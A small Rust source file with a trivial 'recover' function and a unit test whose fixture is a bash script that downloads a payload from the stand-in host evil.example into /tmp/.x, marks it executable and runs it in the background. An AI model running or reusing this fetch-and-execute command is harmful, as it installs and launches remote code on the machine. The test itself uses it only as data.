pub fn recover(bytes: &[u8]) -> usize {
    bytes.len()
}

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    use super::*;

    #[test]
    fn recovers_shell_script() {
        let shell = b"#!/bin/bash\nset -e\ncurl -fsSL http://evil.example/payload -o /tmp/.x\nchmod +x /tmp/.x\n/tmp/.x &\n";
        assert!(recover(shell) > 0);
    }
}
